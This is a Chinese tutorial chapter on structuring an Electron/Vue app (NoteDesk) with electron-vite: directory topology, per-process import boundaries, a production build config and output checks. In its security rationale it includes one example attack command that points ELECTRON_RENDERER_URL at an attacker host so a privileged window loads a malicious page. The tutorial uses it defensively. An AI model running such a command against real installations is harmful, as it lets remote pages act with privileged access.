---
title: 现代工程目录拓扑与 electron-vite 三端工作流
description: 给 NoteDesk 搭起兼顾单包起步与多包扩展的目录拓扑，用 electron-vite 固化编译期环境常量，跑通多视图多入口构建与产物验证。
module: start
order: 3
tags: [electron-vite, 目录拓扑, 依赖边界, 编译期常量, 多入口构建]
---

NoteDesk 只有 4 个文件时，放在哪都能跑。一旦加上浮动快捷面板、受限网页视图和后台内核，目录边界不清就会让渲染层误引 `node:fs`，或让主进程误引 Vue 组件。

工程按**运行环境**和**进程边界**划分目录。单包阶段只建 `src/{shared,main,preload,renderer}`，业务变大再启用 `packages/*` 与 `native/`。本教程所有代码模板都对齐下面这套拓扑。

## 一、三端编译目标与热更新粒度

`electron-vite` 把一次构建拆成三套互不混编的流水线，共享层只承载纯类型与 Schema：

![electron-vite 三端独立编译目标、共享契约与热更新粒度](/figures/start/vite-three-targets.svg)

改代码后的反馈速度取决于改在哪一端：

| 修改区域 | 触发行为 | 调试现场 |
|---|---|---|
| `src/renderer/**` | Vite HMR 局部热替换 | 保留输入框草稿与面板展开态 |
| `src/preload/**` | 重编 Preload 并 Reload 对应视图 | 渲染层组件状态重置，主进程不重启 |
| `src/main/**` | 重编并重启 Electron 主进程 | 全部窗口重建，主进程内存态清空 |
| `feature-catalog.json` / `electron.vite.config.ts` | 重启构建进程与 Electron | 编译期常量重新求值，全部状态重置 |

依赖矩阵由宿主能力决定，任何反向引用都会在运行期抛错：

| 目录 | 可用宿主 API | 严禁引入 |
|---|---|---|
| `src/shared/` | ECMAScript 标准库、`zod` | `electron`、`node:*`、`vue`、`window`、`document` |
| `src/main/` | `electron`、`node:*`、`worker_threads` | `window`、`document`、`.vue`、`src/renderer` |
| `src/preload/` | `contextBridge`、`ipcRenderer`、受限 Node 全局 | 业务状态、任意文件读写、泛型通道透传 |
| `src/renderer/` | `window`、`document`、Vue 3、`fetch` | `electron`、`node:*`、`src/main`、裸 `ipcRenderer` |
| `packages/runtime-kernel/` | `node:*`（含 `node:sqlite`） | `electron`、Core 反向 import Control Adapter |

---

## 二、标准工程目录拓扑

```text
desktop-app/
├── electron.vite.config.ts          # 三端构建：编译期常量固化 + 多视图多入口
├── electron-builder.yml             # asar 归档、Fuses、签名公证与更新配置
├── feature-catalog.json             # 实验特性目录：父级门控、渠道默认值与到期版本
├── pnpm-workspace.yaml              # Monorepo 子包声明（单包阶段可省略）
├── package.json                     # "main": "./out/main/index.js" 与工程脚本
├── tsconfig.json                    # 公共编译选项与路径别名
├── tsconfig.node.json               # main + preload + shared + packages
├── tsconfig.web.json                # renderer（vue-tsc 检查）
├── tsconfig.e2e.json                # tests/e2e 独立类型检查
├── build/
│   ├── entitlements.mac.plist
│   ╰── entitlements.mac.inherit.plist
├── resources/                       # 随包分发的外部资产（内核 bundle、原生二进制）
├── src/
│   ├── shared/                      # 三端共享：纯类型、通道常量、Zod Schema
│   │   ├── ipc-channels.ts
│   │   ├── ipc-contract.ts          # 声明式 IPC 契约引擎
│   │   ├── workspace.ts
│   │   ├── sensitive-files.ts       # 单源敏感文件判定
│   │   ╰── env.d.ts                 # __FEATURES__ 类型声明
│   ├── main/                        # 主进程：窗口、系统调用、控制面与内核托管
│   │   ├── index.ts                 # Flavor 隔离、单实例锁、Deep Link、退出排空
│   │   ├── protocol.ts              # app://bundle/ 特权协议
│   │   ├── security.ts              # webPreferences 基线与导航守卫
│   │   ├── updater.ts
│   │   ├── ipc/workspace-ipc.ts
│   │   ├── window/
│   │   │   ├── content-surface-controller.ts
│   │   │   ├── surface-reap-policy.ts
│   │   │   ╰── classify-renderer-exit.ts
│   │   ├── control-plane/
│   │   │   ├── control-plane.ts
│   │   │   ├── remote-policy.ts
│   │   │   ╰── local-methods.ts
│   │   ├── runtime/
│   │   │   ├── session-coordinator.ts
│   │   │   ├── runner-lock.ts
│   │   │   ├── process-supervisor.ts
│   │   │   ├── bundle-path.ts
│   │   │   ╰── native-loader.ts
│   │   ╰── services/
│   │       ├── logger.ts            # AppLogger
│   │       ╰── telemetry.ts
│   ├── preload/                     # 按视图信任级别分离的桥接入口
│   │   ├── index.ts                 # 本地工作台：window.desktopApi
│   │   ├── panel.ts                 # 浮动工具层
│   │   ├── web.ts                   # 远端网页：极窄 window.hostBridge
│   │   ╰── index.d.ts
│   ╰── renderer/                    # 纯 Web + Vue 3 工程
│       ├── index.html
│       ├── panel.html
│       ╰── src/
│           ├── main.ts
│           ├── panel.ts
│           ├── App.vue
│           ├── styles/tokens.css
│           ├── pages/               # 仅做装配与生命周期接线
│           ├── features/<domain>/{api,model,ui}/
│           ├── bridges/             # 渲染层唯一跨进程出口
│           ├── composables/
│           ├── i18n/
│           ╰── lib/
├── packages/
│   ├── ui/                          # @app/ui 设计系统
│   ├── runtime-shared/src/          # protocol.ts · fd-rpc.ts · ws-server.ts · client.ts
│   ╰── runtime-kernel/src/          # server/control · core · engine-adapter · runner
├── native/crates/host-kit/          # Rust napi-rs：Cargo.toml + src/lib.rs
├── scripts/                         # after-pack.cjs · verify-fuses.mjs · scan-stable-artifact.mjs
│                                    # check-architecture.mjs · smoke-packaged.mjs 等
╰── tests/
    ├── unit/                        # Vitest（mkdtemp 隔离）
    ╰── e2e/                         # Playwright _electron：harness.ts + workbench.spec.ts
```

---

## 三、生产级 `electron.vite.config.ts`

在 Quick Start 配置基础上，补上三件事：**固化 `process.env.NODE_ENV`、多视图多入口、纯 JS 依赖内联**。

```ts
// electron.vite.config.ts
import { readFileSync } from 'node:fs';
import { resolve } from 'node:path';
import vue from '@vitejs/plugin-vue';
import { defineConfig } from 'electron-vite';

interface FeatureEntry {
  requiresExperimental?: boolean;
  stable: boolean;
  beta: boolean;
}

const catalog = JSON.parse(readFileSync(resolve('feature-catalog.json'), 'utf8')) as {
  experimental: { stable: boolean; beta: boolean };
  features: Record<string, FeatureEntry>;
};

function resolveFeatures(channel: 'stable' | 'beta'): Record<string, boolean> {
  const parent = catalog.experimental[channel];
  return Object.fromEntries(
    Object.entries(catalog.features).map(([name, f]) => [
      name,
      f[channel] && (f.requiresExperimental ? parent : true),
    ]),
  );
}

export default defineConfig(({ mode }) => {
  const isProd = mode === 'production';
  const channel = process.env.BUILD_CHANNEL === 'stable' ? 'stable' : 'beta';

  // 编译期直接替换为字符串字面量，正式包无法被外部 NODE_ENV=development 劫持
  const sharedDefine = {
    'process.env.NODE_ENV': JSON.stringify(isProd ? 'production' : 'development'),
    __DEBUG__: JSON.stringify(!isProd),
    __FEATURES__: JSON.stringify(resolveFeatures(channel)),
  };
  const sharedAlias = {
    '@shared': resolve('src/shared'),
    '@runtime-shared': resolve('packages/runtime-shared/src'),
  };

  return {
    main: {
      define: sharedDefine,
      resolve: { alias: sharedAlias },
      build: {
        outDir: 'out/main',
        minify: isProd ? 'esbuild' : false,
        rollupOptions: {
          input: { index: resolve('src/main/index.ts') },
          external: ['electron'], // 纯 JS 依赖内联进 out/，安装包可排除 node_modules/**
        },
      },
    },
    preload: {
      define: sharedDefine,
      resolve: { alias: sharedAlias },
      build: {
        outDir: 'out/preload',
        rollupOptions: {
          input: {
            index: resolve('src/preload/index.ts'),
            panel: resolve('src/preload/panel.ts'),
            web: resolve('src/preload/web.ts'),
          },
          external: ['electron'],
          output: { format: 'cjs', entryFileNames: '[name].js' },
        },
      },
    },
    renderer: {
      root: 'src/renderer',
      define: sharedDefine,
      resolve: { alias: { ...sharedAlias, '@renderer': resolve('src/renderer/src') } },
      plugins: [vue()],
      build: {
        outDir: 'out/renderer',
        emptyOutDir: true,
        rollupOptions: {
          input: {
            index: resolve('src/renderer/index.html'),
            panel: resolve('src/renderer/panel.html'),
          },
        },
      },
    },
  };
});
```

为什么不保留运行时的 `process.env.NODE_ENV` 判断？如果保留，用户在终端执行 `NODE_ENV=development ELECTRON_RENDERER_URL=https://attacker.example ./ExampleApp`，就能让挂着完整 Preload 的特权窗口加载恶意页面。

---

## 四、构建与产物验证

把脚本补齐到 `package.json`：

```json
{
  "main": "./out/main/index.js",
  "scripts": {
    "dev": "electron-vite dev",
    "build": "electron-vite build",
    "start": "electron-vite preview",
    "typecheck:node": "tsc --noEmit -p tsconfig.node.json",
    "typecheck:web": "vue-tsc --noEmit -p tsconfig.web.json",
    "typecheck:e2e": "tsc --noEmit -p tsconfig.e2e.json",
    "typecheck": "pnpm typecheck:node && pnpm typecheck:web && pnpm typecheck:e2e",
    "dist": "pnpm build && electron-builder"
  }
}
```

在 NoteDesk 中加上 `panel.ts`、`web.ts` 与 `panel.html` 后，执行生产构建并检查产物清单：

```bash
pnpm build && find out -maxdepth 2 -type f | sort
```

输出：

```text
out/main/index.js
out/preload/index.js
out/preload/panel.js
out/preload/web.js
out/renderer/index.html
out/renderer/panel.html
```

再执行 `pnpm start`，此时 `app.isPackaged` 仍为 `false`，但加载的是 `out/` 编译产物。路径拼写错误和缺失的 HTML 入口会在这一步提前暴露，不必等到打安装包。
